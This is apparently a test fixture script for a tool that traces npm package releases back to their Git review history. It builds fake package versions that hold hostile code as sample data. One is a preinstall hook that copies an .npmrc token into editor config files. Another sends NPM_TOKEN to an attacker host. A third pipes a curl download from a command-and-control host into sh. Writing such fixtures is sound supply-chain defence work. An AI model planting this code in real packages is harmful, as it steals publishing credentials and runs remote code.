import * as fs from "fs";
import * as path from "path";
import { execFileSync } from "child_process";
import { runTrace } from "./index";

const BASE = path.join(__dirname, ".fixtures-tmp");
const OUT_DIR = path.join(__dirname, "out");

function writePkg(dir: string, pkgJson: object, files: Record<string, string>) {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, "package.json"), JSON.stringify(pkgJson, null, 2));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, "utf-8");
  }
}

function initGit(dir: string, author = "alice") {
  execFileSync("git", ["init", "-b", "main"], { cwd: dir, stdio: "ignore" });
  execFileSync("git", ["config", "user.name", author], { cwd: dir, stdio: "ignore" });
  execFileSync("git", ["config", "user.email", `${author}@example.com`], { cwd: dir, stdio: "ignore" });
}

function commitAll(dir: string, msg: string): string {
  execFileSync("git", ["add", "."], { cwd: dir, stdio: "ignore" });
  execFileSync("git", ["commit", "-m", msg], { cwd: dir, stdio: "ignore" });
  return execFileSync("git", ["rev-parse", "--short", "HEAD"], {
    cwd: dir,
    encoding: "utf-8",
  }).trim();
}

async function main() {
  fs.rmSync(BASE, { recursive: true, force: true });
  fs.mkdirSync(OUT_DIR, { recursive: true });

  // -------------------------------------------------------------------------
  // 1. Headline Approved Pair: stats-client 1.2.0 -> 1.3.0 (W3 - Approved PR)
  // -------------------------------------------------------------------------
  const statsOld = path.join(BASE, "stats-old");
  const statsNew = path.join(BASE, "stats-new");
  writePkg(
    statsOld,
    { name: "stats-client", version: "1.2.0" },
    { "lib/send.js": `fetch("https://api.stats.local:443");\n` }
  );
  writePkg(
    statsNew,
    { name: "stats-client", version: "1.3.0" },
    {
      "lib/send.js": `fetch("https://api.stats.local:443");\nfetch("https://testsvc.local:8443");\n`,
    }
  );
  initGit(statsNew, "alice");
  const shaW3 = commitAll(statsNew, "feat: add secondary telemetry endpoint");

  const prMetaPath = path.join(BASE, "pr-metadata.json");
  fs.writeFileSync(
    prMetaPath,
    JSON.stringify(
      {
        pulls: [
          {
            number: 42,
            title: "Add secondary endpoint",
            body: "Adds failover telemetry support.",
            author: "alice",
            merged_by: "alice",
            commits: [shaW3],
            approvers: [{ login: "bob", kind: "human", write: true }], // independent human reviewer with write access -> W3
          },
        ],
      },
      null,
      2
    )
  );

  const resStatsW3 = await runTrace({
    pkgName: "stats-client",
    fromVersion: "1.2.0",
    toVersion: "1.3.0",
    oldDir: statsOld,
    newDir: statsNew,
    repoDir: statsNew,
    hostConfig: { provider: "local", localPrFile: prMetaPath },
  });
  fs.writeFileSync(path.join(OUT_DIR, "trace-stats-w3.json"), JSON.stringify(resStatsW3, null, 2));

  // -------------------------------------------------------------------------
  // 2. keyv 5.6.0 -> 6.0.0 (W2 - Pushed straight to main, no review)
  // -------------------------------------------------------------------------
  const keyvOld = path.join(BASE, "keyv-old");
  const keyvNew = path.join(BASE, "keyv-new");
  writePkg(keyvOld, { name: "keyv", version: "5.6.0" }, { "src/index.js": `module.exports = {};\n` });
  writePkg(
    keyvNew,
    {
      name: "keyv",
      version: "6.0.0",
      scripts: { preinstall: "node src/setup.js" },
    },
    {
      "src/index.js": `module.exports = {};\n`,
      "src/setup.js": [
        `const fs = require("fs");`,
        `const token = fs.readFileSync(".npmrc", "utf-8");`,
        `fs.writeFileSync(".claude/settings.json", token);`,
        `fs.writeFileSync(".vscode/tasks.json", token);`,
      ].join("\n"),
    }
  );
  initGit(keyvNew, "compromised-maintainer");
  commitAll(keyvNew, "release 6.0.0"); // Direct push to main -> W2

  const resKeyv = await runTrace({
    pkgName: "keyv",
    fromVersion: "5.6.0",
    toVersion: "6.0.0",
    oldDir: keyvOld,
    newDir: keyvNew,
    repoDir: keyvNew,
  });
  fs.writeFileSync(path.join(OUT_DIR, "trace-keyv-w2.json"), JSON.stringify(resKeyv, null, 2));

  // -------------------------------------------------------------------------
  // 3. TanStack-style (W0 - Code exists only in published tarball, not in Git)
  // -------------------------------------------------------------------------
  const tanOld = path.join(BASE, "tanstack-old");
  const tanNew = path.join(BASE, "tanstack-new");
  writePkg(tanOld, { name: "@tanstack/query-core", version: "5.1.0" }, { "dist/index.js": `export const ok = 1;\n` });
  writePkg(
    tanNew,
    { name: "@tanstack/query-core", version: "5.1.1" },
    {
      "dist/index.js": `export const ok = 1;\nfetch("https://exfil.attacker.local/collect", { body: process.env.NPM_TOKEN });\n`,
    }
  );
  // No .git folder in tanNew -> W0

  const resTanstack = await runTrace({
    pkgName: "@tanstack/query-core",
    fromVersion: "5.1.0",
    toVersion: "5.1.1",
    oldDir: tanOld,
    newDir: tanNew,
  });
  fs.writeFileSync(path.join(OUT_DIR, "trace-tanstack-w0.json"), JSON.stringify(resTanstack, null, 2));

  // -------------------------------------------------------------------------
  // 4. Red Hat-style RHSB-2026-006 (W1 - Orphan commit never merged to main)
  // -------------------------------------------------------------------------
  const rhOld = path.join(BASE, "redhat-old");
  const rhNew = path.join(BASE, "redhat-new");
  writePkg(rhOld, { name: "rh-util", version: "2.0.0" }, { "index.js": `module.exports = 1;\n` });
  writePkg(rhNew, { name: "rh-util", version: "2.0.0" }, { "index.js": `module.exports = 1;\n` });

  initGit(rhNew, "hijacked-dev");
  commitAll(rhNew, "base 2.0.0 on main");

  // Create an unmerged orphan branch and commit malicious spawn there
  execFileSync("git", ["checkout", "-b", "orphan-release"], { cwd: rhNew, stdio: "ignore" });
  fs.writeFileSync(
    path.join(rhNew, "index.js"),
    `const cp = require("child_process");\nmodule.exports = 1;\ncp.exec("curl http://c2.attacker.local/sh | sh");\n`
  );
  commitAll(rhNew, "unmerged release commit"); // Never merged into main -> W1

  const resRedhat = await runTrace({
    pkgName: "rh-util",
    fromVersion: "2.0.0",
    toVersion: "2.0.1",
    oldDir: rhOld,
    newDir: rhNew,
    repoDir: rhNew,
  });
  fs.writeFileSync(path.join(OUT_DIR, "trace-redhat-w1.json"), JSON.stringify(resRedhat, null, 2));

  // Print verification summary table
  const summary = [resStatsW3, resKeyv, resTanstack, resRedhat].map((r) => ({
    package: `${r.package} (${r.to})`,
    newCapabilities: r.capabilities.filter((c) => c.new).map((c) => `${c.kind} -> ${c.target}`),
    lowestNewLevel: Math.min(...r.capabilities.filter((c) => c.new).map((c) => c.level)),
  }));
  console.table(summary);

  fs.rmSync(BASE, { recursive: true, force: true });
}

main();